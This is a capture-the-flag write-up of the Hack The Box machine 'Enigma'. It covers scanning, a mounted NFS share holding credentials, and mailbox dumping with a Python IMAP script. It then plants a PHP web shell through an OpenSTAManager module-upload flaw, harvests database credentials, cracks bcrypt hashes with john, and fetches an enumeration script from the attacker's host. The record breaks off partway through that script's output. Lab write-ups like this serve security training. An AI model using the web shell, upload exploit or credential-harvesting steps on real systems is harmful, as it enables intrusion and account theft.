---
title: "Hack The Box Machine Season 11 - Enigma - Easy - Linux"
date: 2026-09-09 03:17:14 +0700
categories: [hack-the-box, machine]
tags: [ctf-challenges, htb, lab, season-11]
render_with_liquid: false
---

Difficulty: Easy - Linux

Starting nmap scan

![](/assets/img/hack-the-box-machine-season-11-enigma-easy-linux/hack-the-box-machine-season-11-enigma-easy-linux-1af94b18cafb6d61bad5dfb3a58bd23f.png)

```bash
┌──(nhannha㉿conmeo)-[~]
└─$ sudo nmap 10.129.239.191 -A -T4
[sudo] password for nhannha:
Starting Nmap 7.95 ( https://nmap.org ) at 2026-08-10 09:18 EDT
Nmap scan report for 10.129.239.191
Host is up (0.47s latency).
Not shown: 992 closed tcp ports (reset)
PORT     STATE SERVICE  VERSION
22/tcp   open  ssh      OpenSSH 9.6p1 Ubuntu 3ubuntu13.16 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 0c:4b:d2:76:ab:10:06:92:05:dc:f7:55:94:7f:18:df (ECDSA)
|_  256 2d:6d:4a:4c:ee:2e:11:b6:c8:90:e6:83:e9:df:38:b0 (ED25519)
80/tcp   open  http     nginx 1.24.0 (Ubuntu)
|_http-server-header: nginx/1.24.0 (Ubuntu)
|_http-title: Did not follow redirect to http://enigma.htb/
110/tcp  open  pop3     Dovecot pop3d
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=enigma
| Subject Alternative Name: DNS:enigma
| Not valid before: 2026-02-18T20:33:33
|_Not valid after:  2036-02-16T20:33:33
|_pop3-capabilities: RESP-CODES SASL STLS TOP PIPELINING UIDL CAPA AUTH-RESP-CODE
111/tcp  open  rpcbind  2-4 (RPC #100000)
| rpcinfo:
|   program version    port/proto  service
|   100000  2,3,4        111/tcp   rpcbind
|   100000  2,3,4        111/udp   rpcbind
|   100000  3,4          111/tcp6  rpcbind
|   100000  3,4          111/udp6  rpcbind
|   100003  3,4         2049/tcp   nfs
|   100003  3,4         2049/tcp6  nfs
|   100005  1,2,3      32857/tcp6  mountd
|   100005  1,2,3      46304/udp   mountd
|   100005  1,2,3      52700/udp6  mountd
|   100005  1,2,3      55931/tcp   mountd
|   100021  1,3,4      36077/udp6  nlockmgr
|   100021  1,3,4      41323/udp   nlockmgr
|   100021  1,3,4      44499/tcp   nlockmgr
|   100021  1,3,4      46155/tcp6  nlockmgr
|   100024  1          43513/tcp6  status
|   100024  1          51045/udp6  status
|   100024  1          55173/udp   status
|   100024  1          58595/tcp   status
|   100227  3           2049/tcp   nfs_acl
|_  100227  3           2049/tcp6  nfs_acl
143/tcp  open  imap     Dovecot imapd (Ubuntu)
|_imap-capabilities: IMAP4rev1 SASL-IR ID have more listed post-login capabilities LITERAL+ STARTTLS IDLE LOGINDISABLEDA0001 LOGIN-REFERRALS OK ENABLE Pre-login
| ssl-cert: Subject: commonName=enigma
| Subject Alternative Name: DNS:enigma
| Not valid before: 2026-02-18T20:33:33
|_Not valid after:  2036-02-16T20:33:33
|_ssl-date: TLS randomness does not represent time
993/tcp  open  ssl/imap Dovecot imapd (Ubuntu)
|_imap-capabilities: IMAP4rev1 SASL-IR ID have listed more capabilities LITERAL+ post-login LOGIN-REFERRALS IDLE AUTH=PLAINA0001 OK ENABLE Pre-login
| ssl-cert: Subject: commonName=enigma
| Subject Alternative Name: DNS:enigma
| Not valid before: 2026-02-18T20:33:33
|_Not valid after:  2036-02-16T20:33:33
|_ssl-date: TLS randomness does not represent time
995/tcp  open  ssl/pop3 Dovecot pop3d
| ssl-cert: Subject: commonName=enigma
| Subject Alternative Name: DNS:enigma
| Not valid before: 2026-02-18T20:33:33
|_Not valid after:  2036-02-16T20:33:33
|_pop3-capabilities: RESP-CODES SASL(PLAIN) USER TOP PIPELINING UIDL CAPA AUTH-RESP-CODE
|_ssl-date: TLS randomness does not represent time
2049/tcp open  nfs_acl  3 (RPC #100227)
Device type: general purpose
Running: Linux 4.X|5.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
OS details: Linux 4.15 - 5.19
Network Distance: 2 hops
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

TRACEROUTE (using port 1025/tcp)
HOP RTT       ADDRESS
1   502.15 ms 10.10.16.1
2   342.65 ms 10.129.239.191

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 64.68 seconds

┌──(nhannha㉿conmeo)-[~]
└─$
```

Show available mount and check the file has been public

![](/assets/img/hack-the-box-machine-season-11-enigma-easy-linux/hack-the-box-machine-season-11-enigma-easy-linux-9a5acafcbc2f86631ea10eb763f9a02c.png)

```bash
┌──(nhannha㉿conmeo)-[~]
└─$ showmount -e 10.129.239.191
Export list for 10.129.239.191:
/srv/nfs/onboarding *

┌──(nhannha㉿conmeo)-[~]
└─$ mkdir /tmp/test-nfs

┌──(nhannha㉿conmeo)-[~]
└─$ sudo mount -t nfs 10.129.239.191:/onboarding /tmp/test-nfs  -o nolock
mount.nfs: access denied by server while mounting 10.129.239.191:/onboarding

┌──(nhannha㉿conmeo)-[~]
└─$ sudo mount -t nfs 10.129.239.191:/ /tmp/test-nfs  -o nolock

┌──(nhannha㉿conmeo)-[~]
└─$ tree /tmp/test-nfs
/tmp/test-nfs
└── srv
    └── nfs
        └── onboarding
            └── New_Employee_Access.pdf

4 directories, 1 file

┌──(nhannha㉿conmeo)-[~]
└─$

```

Check the pdf file and found a new domain to access with provided credentials for new employees

![](/assets/img/hack-the-box-machine-season-11-enigma-easy-linux/hack-the-box-machine-season-11-enigma-easy-linux-dbcdb5ecce9d690e128c9585b8e6297c.png)

```pdf
Enigma Corp
IT Department - New Employee System Access
Employee:Kevin Mitchell
Department:Operations
Provisioned by:IT Department
Date:2024-03-01
Webmail Access
URL:http://mail001.enigma.htb
Username:kevin
Password:Enigma2024!
Please change your password upon first login.
For support contact: it@enigma.htb
This document contains confidential internal information intended solely for the recipient. Unauthorized access, disclosure, or distribution is strictly prohibited.
Generated automatically by Enigma Corp Identity Management System.
```

Add the sub domain to /etc/host and then access to the web

![](/assets/img/hack-the-box-machine-season-11-enigma-easy-linux/hack-the-box-machine-season-11-enigma-easy-linux-10cceccedc175b8a9332ec751de0b4fd.png)

Sign in using provided credentials, found an welcome email

```mail
## Welcome to Enigma Corp, Kevin![](http://mail001.enigma.htb/?_task=mail&_action=show&_uid=2&_mbox=INBOX "Open in new window")

![Contact photo](http://mail001.enigma.htb/skins/elastic/images/contactpic.svg)

From [sarah@enigma.htb](mailto:sarah@enigma.htb "sarah@enigma.htb") on 2026-02-18 16:29

[Details](http://mail001.enigma.htb/?_task=mail&_caps=pdf%3D1%2Cflash%3D0%2Ctiff%3D0%2Cwebp%3D1%2Cpgpmime%3D0&_uid=2&_mbox=INBOX&_action=show#headers) [Headers](http://mail001.enigma.htb/?_task=mail&_caps=pdf%3D1%2Cflash%3D0%2Ctiff%3D0%2Cwebp%3D1%2Cpgpmime%3D0&_uid=2&_mbox=INBOX&_action=show#all-headers)

Hi Kevin,

Welcome to the team! We're thrilled to have you on board at Enigma Corp.

A little about us â€” Enigma Corp is a mid-sized technology and operations firm specializing in infrastructure management and enterprise solutions. We've been growing rapidly over the past few years and we're excited to have fresh talent joining us.

I'm Sarah from the Accounts department. I'll be your point of contact for any finance-related queries during your onboarding period.

We're still finalizing a few of your onboarding details â€” your system access, equipment setup, and department introductions are all being arranged by the IT team. You should be receiving your access credentials shortly via the company shared drive.

In the meantime, don't hesitate to reach out if you have any questions. We want to make sure your first few days are as smooth as possible.

Looking forward to working with you!

Best regards,
Sarah
Accounts Department
Enigma Corp
[sarah@enigma.htb](mailto:sarah@enigma.htb)
```

Using the mail of sender: Sarah and provided password to read her email on mail server. Creating script test

```python
from imap_tools import MailBox
from bs4 import BeautifulSoup

HOST = "10.129.239.191"
USER = "sarah"
PASSWORD = "Enigma2024!"

def clean_html(html):
    if not html:
        return ""
    return BeautifulSoup(html, "html.parser").get_text(separator="\n")

with MailBox(HOST).login(USER, PASSWORD) as mailbox:
    folders = mailbox.folder.list()

    print(f"[+] Found {len(folders)} folder(s)\n")

    for folder in folders:
        print("=" * 100)
        print(f"[Folder] {folder.name}")
        print("=" * 100)

        mailbox.folder.set(folder.name)

        count = 0
        for msg in mailbox.fetch(mark_seen=False):
            count += 1

            print(f"UID     : {msg.uid}")
            print(f"Subject : {msg.subject}")
            print(f"From    : {msg.from_}")
            print(f"To      : {msg.to}")
            print(f"Date    : {msg.date}")
            print("-" * 100)
            print("[Body]")
            print("-" * 100)

            body = msg.text or clean_html(msg.html)
            if body:
                print(body.strip())
            else:
                print("<No body>")

            if msg.attachments:
                print("\n[Attachments]")
                for att in msg.attachments:
                    print(f" - {att.filename} ({att.size} bytes)")

            print("=" * 100)
            print()

        print(f"[+] {count} message(s) in {folder.name}\n")
```

Run the script and found another sub domain and it's credentials for admin user

![](/assets/img/hack-the-box-machine-season-11-enigma-easy-linux/hack-the-box-machine-season-11-enigma-easy-linux-db0e01676a4491296e5ba3728ba9248c.png)

```bash
┌──(myenv)─(nhannha㉿conmeo)-[~/htbMachine/season-11/enigma]
└─$ python3 scanEmail.py
[+] Found 2 folder(s)

====================================================================================================
[Folder] Trash
====================================================================================================
[+] 0 message(s) in Trash

====================================================================================================
[Folder] INBOX
====================================================================================================
UID     : 4
Subject : Re: OpenSTAManager Access Request
From    : it@enigma.htb
To      : ('sarah@enigma.htb',)
Date    : 2026-02-19 10:22:00+00:00
----------------------------------------------------------------------------------------------------
[Body]
----------------------------------------------------------------------------------------------------
Hi Sarah,

Apologies for the delay. I have provisioned your access. Please find the details below:

URL: http://support_001.enigma.htb
Username: admin
Password: Ne3s4rtars78s

Note: I will create a dedicated account for you shortly, for now you can use the admin account to get started.

Regards,
IT Support
Enigma Corp
====================================================================================================

[+] 1 message(s) in INBOX


┌──(myenv)─(nhannha㉿conmeo)-[~/htbMachine/season-11/enigma]
└─$
```

Add new sub domain to /etc/hosts and access to the web

![](/assets/img/hack-the-box-machine-season-11-enigma-easy-linux/hack-the-box-machine-season-11-enigma-easy-linux-7240d94e537d922bbbcf175709345197.png)

Sign in using admin account, identified service version: 2.9.8 (R5ff39df9b)

![](/assets/img/hack-the-box-machine-season-11-enigma-easy-linux/hack-the-box-machine-season-11-enigma-easy-linux-cf210cb3c5e0d365e1e81d4188d57a18.png)

Found a CVE-2026-38751 that OpenSTAManager version 2.10 and earlier contains an arbitrary file upload vulnerability in the module update functionality.

![](/assets/img/hack-the-box-machine-season-11-enigma-easy-linux/hack-the-box-machine-season-11-enigma-easy-linux-00ad5d149ca88777fe9e8622785deb7e.png)

Create a module that contains a shell

![](/assets/img/hack-the-box-machine-season-11-enigma-easy-linux/hack-the-box-machine-season-11-enigma-easy-linux-be7e7b647cba40539e636e2cfee6c16c.png)

```bash
┌──(myenv)─(nhannha㉿conmeo)-[~/htbMachine/season-11/enigma]
└─$ tree shell
shell
├── enigmaShell.php
└── MODULE

1 directory, 2 files

┌──(myenv)─(nhannha㉿conmeo)-[~/htbMachine/season-11/enigma]
└─$ cat shell/enigmaShell.php
<?php system($_REQUEST['cmd']); ?>

┌──(myenv)─(nhannha㉿conmeo)-[~/htbMachine/season-11/enigma]
└─$ cat shell/MODULE
name = "shell"
directory = "shell"
version = "1.0"
compatibility = "2.10"
options = ""
icon = "fa fa-bug"
parent = "Dashboard"

┌──(myenv)─(nhannha㉿conmeo)-[~/htbMachine/season-11/enigma]
└─$ zip -r shell.zip shell
  adding: shell/ (stored 0%)
  adding: shell/enigmaShell.php (stored 0%)
  adding: shell/MODULE (deflated 22%)

┌──(myenv)─(nhannha㉿conmeo)-[~/htbMachine/season-11/enigma]
└─$

```

Go to updates tool and upload module that contains shell

![](/assets/img/hack-the-box-machine-season-11-enigma-easy-linux/hack-the-box-machine-season-11-enigma-easy-linux-949f4d8fea8dfa877a744208b4510e41.png)

Checking the result, the module upload successful

![](/assets/img/hack-the-box-machine-season-11-enigma-easy-linux/hack-the-box-machine-season-11-enigma-easy-linux-022645d2058d5131d632ed2fe3e08ee5.png)

Check for the shell

![](/assets/img/hack-the-box-machine-season-11-enigma-easy-linux/hack-the-box-machine-season-11-enigma-easy-linux-9ce2c8aacae0f65732a02cfcee9f1f3f.png)

```bash
┌──(myenv)─(nhannha㉿conmeo)-[~/htbMachine/season-11/enigma]
└─$ curl "http://support_001.enigma.htb/modules/shell/enigmaShell.php?cmd=id" -i
HTTP/1.1 200 OK
Server: nginx/1.24.0 (Ubuntu)
Date: Mon, 10 Aug 2026 14:08:27 GMT
Content-Type: text/html; charset=UTF-8
Transfer-Encoding: chunked
Connection: keep-alive

uid=33(www-data) gid=33(www-data) groups=33(www-data)

┌──(myenv)─(nhannha㉿conmeo)-[~/htbMachine/season-11/enigma]
└─$
```

Creating a reverse shell

![](/assets/img/hack-the-box-machine-season-11-enigma-easy-linux/hack-the-box-machine-season-11-enigma-easy-linux-9245fbf7c023dd0105cba8846adf0631.png)

![](/assets/img/hack-the-box-machine-season-11-enigma-easy-linux/hack-the-box-machine-season-11-enigma-easy-linux-79e087b4ec6eab03a542802cb8314b47.png)

Check for config.inc.php and found database username and password.

![](/assets/img/hack-the-box-machine-season-11-enigma-easy-linux/hack-the-box-machine-season-11-enigma-easy-linux-13396d131b965166aa7c8643f3312c43.png)

```php
...
<SNIP>
...

// Impostazioni di base per l'accesso al database
$db_host = 'localhost';
$db_username = 'brollin';
$db_password = 'Fri3nds@9099';
$db_name = 'openstamanager';
// $port = '|port|';
$db_options = [
    // 'sort_buffer_size' => '2M',
];

// Tema selezionato per il front-end
$theme = 'default';

// Impostazioni di sicurezza
$redirectHTTPS = false; // Redirect automatico delle richieste da HTTP a HTTPS
$disableCSRF = true; // Protezione contro CSRF

// Impostazioni di debug
$debug = false;

$disable_hooks = false;

// Permette di accedere solo con un ip (da utilizzare per manutenzione)
$maintenance_ip = '';
...
<SNIP>
...
```

Check for database running on target, found that the machine running mysql

![](/assets/img/hack-the-box-machine-season-11-enigma-easy-linux/hack-the-box-machine-season-11-enigma-easy-linux-df6407370c58e6035fd8019ac3fdc2dd.png)

```bash
www-data@enigma:~/html/openstamanager/modules/shell$ ls
MODULE	enigmaShell.php
www-data@enigma:~/html/openstamanager/modules/shell$ cd ..
www-data@enigma:~/html/openstamanager/modules$ cd ..
www-data@enigma:~/html/openstamanager$ ls
CHANGELOG.md	   ajax_search.php     cron.php       mariadb_10_x.json  reset.php
FUNDING.yml	   ajax_select.php     editor.php     modules		 settings.json
KNOWN-ISSUES.md    api		       files	      modules.json	 shared_editor.php
LICENSE		   assets	       gulpfile.js    mysql.json	 shortcuts.php
README.md	   checksum.json       include	      mysql_8_3.json	 src
REVISION	   composer.json       index.php      node_modules	 templates
SECURITY.md	   composer.lock       info.php       oauth2.php	 token_login.php
VERSION		   config	       lib	      oauth2_login.php	 update
actions.php	   config.example.php  locale	      package.json	 vendor
add.php		   config.inc.php      log.php	      pdfgen.php	 view.php
ajax.php	   config.php	       logs	      plugins		 views.json
ajax_complete.php  controller.php      mail.php       publiccode.yml	 yarn.lock
ajax_dataload.php  core.php	       manifest.json  rector.php
www-data@enigma:~/html/openstamanager$ vi config.php
www-data@enigma:~/html/openstamanager$ vi config
www-data@enigma:~/html/openstamanager$ vi mysql.json
www-data@enigma:~/html/openstamanager$ vi config.inc.php
www-data@enigma:~/html/openstamanager$ ss -tlnp
State        Recv-Q       Send-Q              Local Address:Port                Peer Address:Port       Process
LISTEN       0            4096                    127.0.0.1:1337                     0.0.0.0:*
LISTEN       0            4096                      0.0.0.0:51503                    0.0.0.0:*
LISTEN       0            100                       0.0.0.0:110                      0.0.0.0:*
LISTEN       0            4096                      0.0.0.0:111                      0.0.0.0:*
LISTEN       0            511                       0.0.0.0:80                       0.0.0.0:*           users:(("nginx",pid=1590,fd=5),("nginx",pid=1589,fd=5))
LISTEN       0            4096                      0.0.0.0:22                       0.0.0.0:*
LISTEN       0            64                        0.0.0.0:2049                     0.0.0.0:*
LISTEN       0            151                     127.0.0.1:3306                     0.0.0.0:*
LISTEN       0            100                       0.0.0.0:143                      0.0.0.0:*
LISTEN       0            100                       0.0.0.0:995                      0.0.0.0:*
LISTEN       0            100                       0.0.0.0:993                      0.0.0.0:*
LISTEN       0            4096                   127.0.0.54:53                       0.0.0.0:*
LISTEN       0            4096                      0.0.0.0:55931                    0.0.0.0:*
LISTEN       0            70                      127.0.0.1:33060                    0.0.0.0:*
LISTEN       0            64                        0.0.0.0:44499                    0.0.0.0:*
LISTEN       0            4096                      0.0.0.0:48527                    0.0.0.0:*
LISTEN       0            100                     127.0.0.1:25                       0.0.0.0:*
LISTEN       0            4096                      0.0.0.0:58595                    0.0.0.0:*
LISTEN       0            4096                127.0.0.53%lo:53                       0.0.0.0:*
LISTEN       0            4096                         [::]:43513                       [::]:*
LISTEN       0            100                          [::]:110                         [::]:*
LISTEN       0            4096                         [::]:111                         [::]:*
LISTEN       0            4096                         [::]:32857                       [::]:*
LISTEN       0            511                          [::]:80                          [::]:*           users:(("nginx",pid=1590,fd=6),("nginx",pid=1589,fd=6))
LISTEN       0            4096                         [::]:22                          [::]:*
LISTEN       0            64                           [::]:2049                        [::]:*
LISTEN       0            100                          [::]:143                         [::]:*
LISTEN       0            100                          [::]:995                         [::]:*
LISTEN       0            100                          [::]:993                         [::]:*
LISTEN       0            4096                         [::]:43683                       [::]:*
LISTEN       0            64                           [::]:46155                       [::]:*
LISTEN       0            4096                         [::]:36417                       [::]:*
LISTEN       0            100                         [::1]:25                          [::]:*
```

Access to the database using gleaned credentials

![](/assets/img/hack-the-box-machine-season-11-enigma-easy-linux/hack-the-box-machine-season-11-enigma-easy-linux-9fa4fc0842ae1070e419bd1e7e98c8c6.png)

```bash
www-data@enigma:~/html/openstamanager$ mysql -u brollin -p
Enter password:
Welcome to the MySQL monitor.  Commands end with ; or \g.
Your MySQL connection id is 64
Server version: 8.0.46-0ubuntu0.24.04.3 (Ubuntu)

Copyright (c) 2000, 2026, Oracle and/or its affiliates.

Oracle is a registered trademark of Oracle Corporation and/or its
affiliates. Other names may be trademarks of their respective
owners.

Type 'help;' or '\h' for help. Type '\c' to clear the current input statement.

mysql>
```

Listing databases, found "openstamanager " and listing it's tables

```mysql
mysql> show databases
    -> ;
+--------------------+
| Database           |
+--------------------+
| information_schema |
| openstamanager     |
| performance_schema |
+--------------------+
3 rows in set (0.00 sec)

mysql> use openstamanager;
Reading table information for completion of table and column names
You can turn off this feature to get a quicker startup with -A

Database changed
mysql> show tables
    -> ;
+---------------------------------+
| Tables_in_openstamanager        |
+---------------------------------+
| an_anagrafiche                  |
| an_anagrafiche_agenti           |
| an_assicurazione_crediti        |
| an_mansioni                     |
| an_nazioni                      |
| an_nazioni_lang                 |
| an_pagamenti_anagrafiche        |
| an_provenienze                  |
| an_provenienze_lang             |
| an_referenti                    |
| an_regioni                      |
| an_regioni_lang                 |
| an_relazioni                    |
| an_relazioni_lang               |
| an_sdi                          |
| an_sedi                         |
| an_sedi_tecnici                 |
| an_settori                      |
| an_settori_lang                 |
| an_tipianagrafiche              |
| an_tipianagrafiche_anagrafiche  |
| an_tipianagrafiche_lang         |
| an_zone                         |
| co_banche                       |
| co_categorie_contratti          |
| co_categorie_contratti_lang     |
| co_contratti                    |
| co_contratti_tipiintervento     |
| co_dichiarazioni_intento        |
| co_documenti                    |
| co_fatturazione_contratti       |
| co_iva                          |
| co_iva_lang                     |
| co_mandati_sepa                 |
| co_movimenti                    |
| co_movimenti_modelli            |
| co_pagamenti                    |
| co_pagamenti_lang               |
| co_pianodeiconti1               |
| co_pianodeiconti2               |
| co_pianodeiconti3               |
| co_preventivi                   |
| co_promemoria                   |
| co_provvigioni                  |
| co_riferimenti_righe            |
| co_righe_ammortamenti           |
| co_righe_contratti              |
| co_righe_documenti              |
| co_righe_preventivi             |
| co_righe_promemoria             |
| co_ritenuta_contributi          |
| co_ritenutaacconto              |
| co_rivalse                      |
| co_scadenziario                 |
| co_stampecontabili              |
| co_staticontratti               |
| co_staticontratti_lang          |
| co_statidocumento               |
| co_statidocumento_lang          |
| co_statipreventivi              |
| co_statipreventivi_lang         |
| co_tipi_scadenze                |
| co_tipi_scadenze_lang           |
| co_tipidocumento                |
| co_tipidocumento_lang           |
| do_categorie                    |
| do_categorie_lang               |
| do_documenti                    |
| do_permessi                     |
| dt_aspettobeni                  |
| dt_aspettobeni_lang             |
| dt_causalet                     |
| dt_causalet_lang                |
| dt_ddt                          |
| dt_porto                        |
| dt_porto_lang                   |
| dt_righe_ddt                    |
| dt_spedizione                   |
| dt_spedizione_lang              |
| dt_statiddt                     |
| dt_statiddt_lang                |
| dt_tipiddt                      |
| dt_tipiddt_lang                 |
| em_accounts                     |
| em_email_attachment             |
| em_email_print                  |
| em_email_receiver               |
| em_email_upload                 |
| em_emails                       |
| em_files_categories_template    |
| em_list_receiver                |
| em_lists                        |
| em_lists_lang                   |
| em_mansioni_template            |
| em_newsletter_receiver          |
| em_newsletters                  |
| em_print_template               |
| em_templates                    |
| em_templates_lang               |
| fe_causali_pagamento_ritenuta   |
| fe_modalita_pagamento           |
| fe_modalita_pagamento_lang      |
| fe_natura                       |
| fe_natura_lang                  |
| fe_regime_fiscale               |
| fe_regime_fiscale_lang          |
| fe_stati_documento              |
| fe_stati_documento_lang         |
| fe_tipi_documento               |
| fe_tipi_documento_lang          |
| fe_tipi_ritenuta                |
| fe_tipo_cassa                   |
| in_fasceorarie                  |
| in_fasceorarie_lang             |
| in_fasceorarie_tipiintervento   |
| in_interventi                   |
| in_interventi_tags              |
| in_interventi_tecnici           |
| in_interventi_tecnici_assegnati |
| in_righe_interventi             |
| in_righe_tipiinterventi         |
| in_statiintervento              |
| in_statiintervento_lang         |
| in_tags                         |
| in_tariffe                      |
| in_tipiintervento               |
| in_tipiintervento_lang          |
| mg_articoli                     |
| mg_articoli_barcode             |
| mg_articoli_lang                |
| mg_articolo_attributo           |
| mg_attributi                    |
| mg_attributi_lang               |
| mg_attributo_combinazione       |
| mg_causali_movimenti            |
| mg_causali_movimenti_lang       |
| mg_combinazioni                 |
| mg_combinazioni_lang            |
| mg_fornitore_articolo           |
| mg_listini                      |
| mg_listini_articoli             |
| mg_movimenti                    |
| mg_piani_sconto                 |
| mg_prezzi_articoli              |
| mg_prodotti                     |
| mg_scorte_sedi                  |
| mg_unitamisura                  |
| mg_valori_attributi             |
| my_componenti                   |
| my_componenti_interventi        |
| my_impianti                     |
| my_impianti_contratti           |
| my_impianti_interventi          |
| my_impianto_componenti          |
| or_ordini                       |
| or_righe_ordini                 |
| or_statiordine                  |
| or_statiordine_lang             |
| or_tipiordine                   |
| or_tipiordine_lang              |
| updates                         |
| zz_api_log                      |
| zz_api_resources                |
| zz_cache                        |
| zz_cache_lang                   |
| zz_categorie                    |
| zz_categorie_lang               |
| zz_check_user                   |
| zz_checklist_items              |
| zz_checklists                   |
| zz_checks                       |
| zz_currencies                   |
| zz_currencies_lang              |
| zz_default_description          |
| zz_default_description_module   |
| zz_events                       |
| zz_field_record                 |
| zz_fields                       |
| zz_files                        |
| zz_files_categories             |
| zz_files_print                  |
| zz_group_module                 |
| zz_group_module_lang            |
| zz_group_segment                |
| zz_group_view                   |
| zz_groups                       |
| zz_groups_lang                  |
| zz_hooks                        |
| zz_hooks_lang                   |
| zz_imports                      |
| zz_imports_lang                 |
| zz_langs                        |
| zz_logs                         |
| zz_marche                       |
| zz_modules                      |
| zz_modules_lang                 |
| zz_notes                        |
| zz_oauth2                       |
| zz_operations                   |
| zz_otp_tokens                   |
| zz_permissions                  |
| zz_plugins                      |
| zz_plugins_lang                 |
| zz_prints                       |
| zz_prints_lang                  |
| zz_segments                     |
| zz_segments_lang                |
| zz_semaphores                   |
| zz_settings                     |
| zz_settings_lang                |
| zz_storage_adapters             |
| zz_tasks                        |
| zz_tasks_lang                   |
| zz_tasks_logs                   |
| zz_tokens                       |
| zz_user_sedi                    |
| zz_users                        |
| zz_views                        |
| zz_views_lang                   |
| zz_widgets                      |
| zz_widgets_lang                 |
+---------------------------------+
221 rows in set (0.00 sec)

mysql>
```

Check for prominent zz_users table, found an user admin and Haris

![](/assets/img/hack-the-box-machine-season-11-enigma-easy-linux/hack-the-box-machine-season-11-enigma-easy-linux-da29eef7b05a7b0fb2cca9b880a8446e.png)

```mysql
mysql> select * from zz_users;
+----+----------+--------------------------------------------------------------+------------------+--------------+----------+---------+---------------------+---------------------+-------------+---------------+---------+
| id | username | password                                                     | email            | idanagrafica | idgruppo | enabled | created_at          | updated_at          | reset_token | image_file_id | options |
+----+----------+--------------------------------------------------------------+------------------+--------------+----------+---------+---------------------+---------------------+-------------+---------------+---------+
|  1 | admin    | $2y$10$rTJVUNyGGKPlhw2cFdf5AeDHVMhnIChddcHx2XxVLMQS2KsuSz4Pu | admin@enigma.htb |            1 |        1 |       1 | 2026-02-18 19:26:52 | 2026-02-18 19:26:52 | NULL        |          NULL |         |
|  2 | haris    | $2y$10$WHf1T79sxjsZongUKT2jGeexTkvihBQyCZeoYXmObiNphrsZDr6eC | haris@enigma.htb |            1 |        5 |       1 | 2026-02-18 20:58:28 | 2026-05-26 11:07:03 | NULL        |          NULL |         |
+----+----------+--------------------------------------------------------------+------------------+--------------+----------+---------+---------------------+---------------------+-------------+---------------+---------+
2 rows in set (0.00 sec)

mysql>
```

Identified the hash was generate using Bcrypt. Start cracking the hash

![](/assets/img/hack-the-box-machine-season-11-enigma-easy-linux/hack-the-box-machine-season-11-enigma-easy-linux-c847000d336cf7fad7acd65afca8b520.png)

```bash
┌──(myenv)─(nhannha㉿conmeo)-[~/htbMachine/season-11/enigma]
└─$ vi harisHash.txt

┌──(myenv)─(nhannha㉿conmeo)-[~/htbMachine/season-11/enigma]
└─$ cat harisHash.txt
$2y$10$WHf1T79sxjsZongUKT2jGeexTkvihBQyCZeoYXmObiNphrsZDr6eC

┌──(myenv)─(nhannha㉿conmeo)-[~/htbMachine/season-11/enigma]
└─$ john --format=bcrypt --wordlist=~/Downloads/rockyou.txt harisHash.txt
Using default input encoding: UTF-8
Loaded 1 password hash (bcrypt [Blowfish 32/64 X3])
Cost 1 (iteration count) is 1024 for all loaded hashes
Will run 2 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
bestfriends      (?)
1g 0:00:00:25 DONE (2026-08-10 10:38) 0.03861g/s 26.40p/s 26.40c/s 26.40C/s purple1..jordan1
Use the "--show" option to display all of the cracked passwords reliably
Session completed.

┌──(myenv)─(nhannha㉿conmeo)-[~/htbMachine/season-11/enigma]
└─$

```

Switch to user haris and get the user flag

![](/assets/img/hack-the-box-machine-season-11-enigma-easy-linux/hack-the-box-machine-season-11-enigma-easy-linux-a5f3d1f01e762ef36759292392eeea60.png)

```bash
www-data@enigma:~/html/openstamanager$ su haris
Password:
haris@enigma:/var/www/html/openstamanager$ cd /home/haris/ ; cat user.txt
xxxxx3dacf44d418c581e0cede9ef8ac
haris@enigma:~$
```

Download lse.sh script

![](/assets/img/hack-the-box-machine-season-11-enigma-easy-linux/hack-the-box-machine-season-11-enigma-easy-linux-cb9b9a9e3478846fda7cc818c065aec3.png)

```bash
haris@enigma:~$ wget http://10.10.17.79:8881/lse.sh
--2026-08-10 14:46:17--  http://10.10.17.79:8881/lse.sh
Connecting to 10.10.17.79:8881... connected.
HTTP request sent, awaiting response... 200 OK
Length: 48875 (48K) [text/x-sh]
Saving to: ‘lse.sh’

lse.sh                    100%[=====================================>]  47.73K  31.1KB/s    in 1.5s

2026-08-10 14:46:20 (31.1 KB/s) - ‘lse.sh’ saved [48875/48875]

haris@enigma:~$ ls
lse.sh  mail  user.txt
haris@enigma:~$ chmod +x lse.sh
haris@enigma:~$
```

Running the script check and get the result.

```bash
haris@enigma:~$ ./lse.sh -l1
---
If you know the current user password, write it here to check sudo privileges: bestfriends
---

 LSE Version: 4.14nw

        User: haris
     User ID: 1000
    Password: ******
        Home: /home/haris
        Path: /usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/usr/games:/usr/local/games:/snap/bin
       umask: 0002

    Hostname: enigma
       Linux: 6.8.0-124-generic
Distribution: Ubuntu 24.04.4 LTS
Architecture: x86_64

=====================( Current Output Verbosity Level: 1 )======================
===============================================================( humanity )=====
[!] nowar0 Should we question autocrats and their "military operations"?... yes!
---
                                      NO
                                      WAR
---
==================================================================( users )=====
[i] usr000 Current user groups............................................. yes!
[*] usr010 Is current user in an administrative group?..................... nope
[*] usr020 Are there other users in administrative groups?................. yes!
---
adm:x:4:syslog
---
[*] usr030 Other users with shell.......................................... yes!
---
root:x:0:0:root:/root:/bin/bash
haris:x:1000:1000:,,,:/home/haris:/bin/bash
---
[i] usr040 Environment information......................................... skip
[i] usr050 Groups for other users.......................................... skip
[i] usr060 Other users..................................................... skip
[*] usr070 PATH variables defined inside /etc.............................. yes!
---
/bin
/etc
/sbin
/usr/bin
/usr/games
/usr/lib/sysstat
/usr/local/bin
/usr/local/games
/usr/local/sbin
/usr/sbin
---
[!] usr080 Is '.' in a PATH variable defined inside /etc?.................. nope
===================================================================( sudo )=====
[!] sud000 Can we sudo without a password?................................. nope
[!] sud010 Can we list sudo commands without a password?................... nope
[!] sud020 Can we sudo with a password?.................................... nope
[!] sud030 Can we list sudo commands with a password?...................... nope
[*] sud040 Can we read sudoers files?...................................... nope
[*] sud050 Do we know if any other users used sudo?........................ nope
============================================================( file system )=====
[*] fst000 Writable files outside user home.............................. yes
---
/var/mail/haris
/var/crash
/var/lib/php/sessions
/var/spool/postfix/dev/urandom
/var/spool/postfix/dev/log
/var/spool/postfix/dev/random
/var/tmp
/var/www/html/openstamanager/modules/shell
/tmp
/tmp/.ICE-unix
